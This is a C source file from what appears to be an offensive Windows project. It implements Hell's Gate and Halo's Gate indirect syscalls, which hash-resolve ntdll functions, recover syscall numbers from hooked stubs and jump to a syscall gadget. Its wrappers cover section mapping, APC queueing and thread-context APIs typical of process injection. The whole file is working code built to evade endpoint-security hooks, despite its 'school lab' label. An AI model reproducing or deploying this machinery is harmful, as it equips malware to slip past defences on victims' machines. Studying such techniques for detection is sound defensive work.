/*
 * syscalls.c - Hell's/Halo's Gate indirect syscall machinery (x64) with a
 * hashed direct-call fallback wrapper (wf_Nx_*) for every required Nt* API.
 * Generated project; authorized school lab use ONLY.
 *
 * x64 only: USE_SYSCALLS=1 && ARCH_X64. All other builds use the pfn path.
 */
#include <windows.h>
#include "runtime.h"
#include "config.h"
#include "hashes.h"
#include "strings.h"
#include "syscalls.h"

#if USE_SYSCALLS && ARCH_X64
#define WF_SC_ACTIVE 1
#else
#define WF_SC_ACTIVE 0
#endif

#if WF_SC_ACTIVE

#define WF_STR_(x) #x
#define WF_STR(x)  WF_STR_(x)

/*
 * Naked indirect syscall stub:
 *   mov r10, rcx                            ; syscall conv fixup
 *   mov eax, dword ptr [rip + wf_ssn_<n>]   ; SSN
 *   jmp qword ptr [rip + wf_g_<n>]          ; ntdll syscall;ret gadget
 */
#define WF_SC_STUB(name, proto)                                         \
    DWORD wf_ssn_##name = 0;                                            \
    void* wf_g_##name  = NULL;                                          \
    __attribute__((naked)) NTSTATUS wf_sc_##name proto {                \
        __asm__ volatile (                                              \
            "mov r10, rcx\n\t"                                          \
            "mov eax, dword ptr [rip + wf_ssn_" WF_STR(name) "]\n\t"    \
            "jmp qword ptr [rip + wf_g_" WF_STR(name) "]");             \
    }

#define WF_SC_FWD(name, callargs) \
    if (wf_g_##name) return wf_sc_##name callargs;

#else

#define WF_SC_STUB(name, proto)
#define WF_SC_FWD(name, callargs)

#endif

/*
 * One wrapper per required Nt* function: indirect syscall when the gate
 * scan produced a gadget, otherwise one-shot hashed resolve + direct call.
 * A failed resolve yields STATUS_UNSUCCESSFUL.
 */
#if WF_SC_ACTIVE
#pragma GCC diagnostic push
#pragma GCC diagnostic ignored "-Wunused-parameter"
#endif

#define WF_SC_API(name, proto, callargs, fhash)                            \
    WF_SC_STUB(name, proto)                                                \
    NTSTATUS wf_Nx_##name proto {                                          \
        typedef NTSTATUS (WINAPI* wf_pfn_##name##_t) proto;                \
        static void* wf_p = NULL;                                          \
        WF_SC_FWD(name, callargs)                                          \
        if (wf_p == (void*)1) return (NTSTATUS)0xC0000001L;                \
        if (wf_p == NULL) {                                                \
            HMODULE m = wf_find_module(HASH_M_NTDLL_DLL);                  \
            wf_p = (m != NULL) ? wf_find_func(m, (fhash)) : NULL;          \
            if (wf_p == NULL) wf_p = (void*)1;                             \
        }                                                                  \
        return ((wf_pfn_##name##_t)wf_p) callargs;                         \
    }

WF_SC_API(NtCreateSection,
    (PHANDLE a0, ACCESS_MASK a1, void* a2, PLARGE_INTEGER a3, ULONG a4, ULONG a5, HANDLE a6),
    (a0, a1, a2, a3, a4, a5, a6), HASH_NTCREATESECTION)

WF_SC_API(NtMapViewOfSection,
    (HANDLE a0, HANDLE a1, void** a2, ULONG_PTR a3, SIZE_T a4, PLARGE_INTEGER a5, PSIZE_T a6, WF_SECTION_INHERIT a7, ULONG a8, ULONG a9),
    (a0, a1, a2, a3, a4, a5, a6, a7, a8, a9), HASH_NTMAPVIEWOFSECTION)

WF_SC_API(NtUnmapViewOfSection,
    (HANDLE a0, void* a1),
    (a0, a1), HASH_NTUNMAPVIEWOFSECTION)

WF_SC_API(NtQueryInformationProcess,
    (HANDLE a0, ULONG a1, void* a2, ULONG a3, ULONG* a4),
    (a0, a1, a2, a3, a4), HASH_NTQUERYINFORMATIONPROCESS)

WF_SC_API(NtQuerySystemInformation,
    (ULONG a0, void* a1, ULONG a2, ULONG* a3),
    (a0, a1, a2, a3), HASH_NTQUERYSYSTEMINFORMATION)

WF_SC_API(NtQueueApcThread,
    (HANDLE a0, void* a1, void* a2, void* a3, void* a4),
    (a0, a1, a2, a3, a4), HASH_NTQUEUEAPCTHREAD)

WF_SC_API(NtCreateEvent,
    (PHANDLE a0, ACCESS_MASK a1, void* a2, ULONG a3, ULONG a4),
    (a0, a1, a2, a3, a4), HASH_NTCREATEEVENT)

WF_SC_API(NtSetEvent,
    (HANDLE a0, ULONG* a1),
    (a0, a1), HASH_NTSETEVENT)

WF_SC_API(NtSignalAndWaitForSingleObject,
    (HANDLE a0, HANDLE a1, BOOLEAN a2, PLARGE_INTEGER a3),
    (a0, a1, a2, a3), HASH_NTSIGNALANDWAITFORSINGLEOBJECT)

WF_SC_API(NtGetContextThread,
    (HANDLE a0, void* a1),
    (a0, a1), HASH_NTGETCONTEXTTHREAD)

WF_SC_API(NtSetContextThread,
    (HANDLE a0, void* a1),
    (a0, a1), HASH_NTSETCONTEXTTHREAD)

WF_SC_API(NtContinue,
    (void* a0, BOOLEAN a1),
    (a0, a1), HASH_NTCONTINUE)

#if WF_SC_ACTIVE
#pragma GCC diagnostic pop
#endif

/* ------------------------------------------------------------------ */
#if WF_SC_ACTIVE

/*
 * Verify a syscall-stub prologue (mov r10, rcx / mov eax, SSN) and extract
 * the SSN. Hooked (patched) stubs are recovered Halo's-Gate style: the
 * nearest clean neighbour at +/-8*k carries one SSN per 0x20-byte stub.
 */
static BOOL wf_scan_stub(unsigned char* addr, DWORD* ssn) {
    int k;
    if (addr[0] == 0x4c && addr[1] == 0x8b && addr[2] == 0xd1 && addr[3] == 0xb8) {
        *ssn = *(const DWORD*)(addr + 4);
        return TRUE;
    }
    for (k = 1; k <= 16; k++) {
        unsigned char* lo = addr - 8 * k;
        unsigned char* hi = addr + 8 * k;
        unsigned long step = (unsigned long)(8 * k);
        BOOL lo_ok = (lo[0] == 0x4c && lo[1] == 0x8b && lo[2] == 0xd1 && lo[3] == 0xb8);
        BOOL hi_ok = (hi[0] == 0x4c && hi[1] == 0x8b && hi[2] == 0xd1 && hi[3] == 0xb8);
        if (!lo_ok && !hi_ok) continue;
        if ((step % 32UL) != 0UL) continue;              /* not a stub boundary */
        if (lo_ok) {                                     /* neighbour below: older SSN */
            *ssn = *(const DWORD*)(lo + 4) + (DWORD)(step / 32UL);
            return TRUE;
        }
        *ssn = *(const DWORD*)(hi + 4) - (DWORD)(step / 32UL);
        return TRUE;
    }
    return FALSE;
}

/* locate the nearest syscall;ret (0f 05 c3) gadget within 0x100 bytes */
static void* wf_scan_gadget(unsigned char* addr) {
    unsigned i;
    for (i = 0; i + 2 < 0x100; i++) {
        if (addr[i] == 0x0f && addr[i + 1] == 0x05 && addr[i + 2] == 0xc3) {
            return addr + i;
        }
    }
    return NULL;
}

#endif /* WF_SC_ACTIVE */

/* ------------------------------------------------------------------ */
void wf_syscalls_init(void) {
#if WF_SC_ACTIVE
    static int wf_init_done = 0;
    HMODULE ntdll;
    int broken = 0;
    if (wf_init_done) return;
    wf_init_done = 1;
    ntdll = wf_find_module(HASH_M_NTDLL_DLL);
    if (ntdll == NULL) return;

#define WF_SC_INIT(name, fhash) {                                          \
        unsigned char* a = (unsigned char*)wf_find_func(ntdll, (fhash));   \
        DWORD ssn = 0;                                                     \
        if (a != NULL && wf_scan_stub(a, &ssn)) {                          \
            wf_ssn_##name = ssn;                                           \
            wf_g_##name = wf_scan_gadget(a);                               \
        }                                                                  \
        if (wf_g_##name == NULL) broken = 1;                               \
    }

    WF_SC_INIT(NtCreateSection, HASH_NTCREATESECTION)
    WF_SC_INIT(NtMapViewOfSection, HASH_NTMAPVIEWOFSECTION)
    WF_SC_INIT(NtUnmapViewOfSection, HASH_NTUNMAPVIEWOFSECTION)
    WF_SC_INIT(NtQueryInformationProcess, HASH_NTQUERYINFORMATIONPROCESS)
    WF_SC_INIT(NtQuerySystemInformation, HASH_NTQUERYSYSTEMINFORMATION)
    WF_SC_INIT(NtQueueApcThread, HASH_NTQUEUEAPCTHREAD)
    WF_SC_INIT(NtCreateEvent, HASH_NTCREATEEVENT)
    WF_SC_INIT(NtSetEvent, HASH_NTSETEVENT)
    WF_SC_INIT(NtSignalAndWaitForSingleObject, HASH_NTSIGNALANDWAITFORSINGLEOBJECT)
    WF_SC_INIT(NtGetContextThread, HASH_NTGETCONTEXTTHREAD)
    WF_SC_INIT(NtSetContextThread, HASH_NTSETCONTEXTTHREAD)
    WF_SC_INIT(NtContinue, HASH_NTCONTINUE)

#undef WF_SC_INIT

    if (broken) wf_dbg(S(S_dbg1));   /* "wf: syscall fallback" */
#endif
}
